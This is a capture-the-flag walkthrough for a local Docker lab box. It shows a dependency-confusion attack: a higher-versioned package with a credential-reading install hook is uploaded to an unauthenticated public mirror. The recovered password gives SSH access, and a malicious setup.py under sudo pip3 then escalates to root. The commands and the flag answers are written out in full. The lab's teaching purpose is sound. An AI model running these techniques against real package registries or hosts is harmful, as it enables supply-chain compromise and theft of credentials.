# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via `docker build -f
docker/Dockerfile .`, running it with a test `CTF_SECRET`, and solving
each flag against that live container. No flag below was read off
disk as a shortcut -- each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it):

```bash
cd docker
docker build -t crateline-noob-confusion .
docker run -d -e CTF_SECRET=<any-string> -p 2222:22 -p 8000:8000 crateline-noob-confusion
```

You start with no credentials at all -- port 8000 is Threadcount's CI
dashboard, port 22 is SSH.

## Flag 1 -- recon (dashboard)

The dashboard's front page leaks a flag straight in an HTML comment:

```
$ curl http://127.0.0.1:8000/
<h1>Threadcount Software -- CI Dashboard</h1>...
<!-- recon flag: HLC{5ceca529e6} -->
```

## Flag 2 -- recon (registry config)

The dashboard links to its own package-index configuration, which
spells out the actual vulnerability in plain English: pip is pointed
at both an internal index and a public mirror with no pinning, and it
takes whichever side reports the higher semantic version.

```
$ curl http://127.0.0.1:8000/api/registry-config
{"note":"Both indexes are checked for every package in requirements.txt.
pip does not prefer --index-url over --extra-index-url -- it picks
whichever side reports the higher version. recon flag: HLC{c0e41fbd02}",
"pip_install_cmd":"pip install -r requirements.txt --index-url
http://localhost:8000/internal/simple/ --extra-index-url
http://localhost:8000/public/simple/",
"project":"billing-service","requirements":["threadcount-render==1.0.0"]}
```

The internal index only has `threadcount-render==1.0.0`. Anyone can
publish to the public mirror with no auth at all -- the actual bug.

## Flag 3 -- publish the dependency-confusion package

Publish `threadcount-render` under a higher version number to the
public mirror, with an `install_hook` that will really execute as the
`ci-runner` OS account the next time CI resolves this dependency. I
had it cat two of ci-runner's own files that the box seeds at
provision time (the CI build-secrets and deploy-password files) so the
next step's build log hands me flags 4 and 5 directly:

```
$ curl -X POST http://127.0.0.1:8000/public/upload -H "Content-Type: application/json" -d '{
  "name": "threadcount-render",
  "version": "9.9.9",
  "install_hook": "cat /home/ci-runner/.build_secrets/flag4_proof.txt; cat /home/ci-runner/.ci_deploy_password"
}'
{"name":"threadcount-render","note":"flag3: HLC{09061ca9bf}","status":"published","version":"9.9.9"}
```

Publishing succeeds with zero authentication -- that response is the
box's own confirmation this is the real bug, not a simulation.

## Flag 4 & Flag 5 -- trigger CI, read the real install-hook output

```
$ curl -X POST http://127.0.0.1:8000/ci/trigger
{"build_id":"7f220cf3"}

$ curl http://127.0.0.1:8000/ci/builds/7f220cf3/log
Build 7f220cf3 started for billing-service
Resolved threadcount-render==9.9.9 from public index
[install-hook stdout]
HLC{f18f136a11}
Deploy credential for ci-runner (rotate every release, nobody has):
password: Threadcount-CI-R3lease!

flag5: HLC{c16d05330e}

Build finished.
```

`pip` really did pick the public 9.9.9 over the internal 1.0.0, and
the install hook really ran as `ci-runner` (via `runuser`) -- that's
flag 4, and it handed back the real deploy password in the same
breath, which is flag 5.

## Flag 6 & Flag 7 -- SSH in as ci-runner

```
$ ssh ci-runner@127.0.0.1 -p 2222
Password: Threadcount-CI-R3lease!

$ cat user.txt
HLC{addac37460}

$ cat notes.txt
To-do:
- Stop letting the pipeline pip-install from two indexes with no
  version pinning via '=='.
- Ops gave me passwordless sudo on 'pip3' for a one-off internal-tool
  install, ages ago. Never got around to asking for anything narrower.

Flag 7: HLC{723216c34d}
```

`notes.txt` is the clue for the final privesc: passwordless `sudo` on
`pip3`.

## Flag 8, 9 & 10 -- sudo pip3 privesc to root (GTFOBins)

`pip3 install` runs an arbitrary `setup.py`'s `egg_info` step as a
subprocess *before* it ever checks whether the package is valid --
that's the GTFOBins primitive. Debian 12's pip is
"externally-managed" (PEP 668), so `--break-system-packages` is needed
on top of `sudo` to get past that unrelated guard rail:

```
$ mkdir -p /tmp/evilpkg
$ echo 'import os; os.system("cat /var/log/ci-audit.log /root/decommission_notes.txt /root/root.txt > /tmp/pwned.txt 2>&1")' > /tmp/evilpkg/setup.py
$ sudo /usr/bin/pip3 install --break-system-packages /tmp/evilpkg
  Preparing metadata (setup.py): started
  Preparing metadata (setup.py): finished with status 'done'
ERROR: No .egg-info directory found in /tmp/pip-pip-egg-info-833xpoa4

$ cat /tmp/pwned.txt
[audit] requirements.txt has no hash-pinning or --index-url-only lock
[audit] ci-runner has broad sudo on pip3, flagged twice, never fixed

Flag 8: HLC{b8392343bb}
This CI box is getting replaced with a real artifact-signing pipeline
next quarter. Until then, 'pip3 install' as root via sudo is apparently
fine.

Flag 9: HLC{288a6c58b5}
HLC{c07a343895}
```

`pip3 install` itself reports an error (no real package to install),
but that's irrelevant -- the `setup.py` already ran as root by the
time that error fires, and the redirected output hands back the audit
log (flag 8), the decommission notes (flag 9), and `/root/root.txt`
(flag 10) in one shot.

## Summary

| Flag | Value pattern | How |
|------|---------------|-----|
| 1 | dashboard HTML comment | `curl /` |
| 2 | registry-config note | `curl /api/registry-config` |
| 3 | publish response | `POST /public/upload` with a higher version |
| 4 | install-hook stdout | `POST /ci/trigger` + read the build log |
| 5 | install-hook stdout | same build log, deploy password included |
| 6 | user.txt | SSH as ci-runner with the recovered password |
| 7 | notes.txt | same SSH session |
| 8 | ci-audit.log | `sudo pip3` GTFOBins privesc, redirected output |
| 9 | decommission_notes.txt | same privesc |
| 10 | root.txt | same privesc |
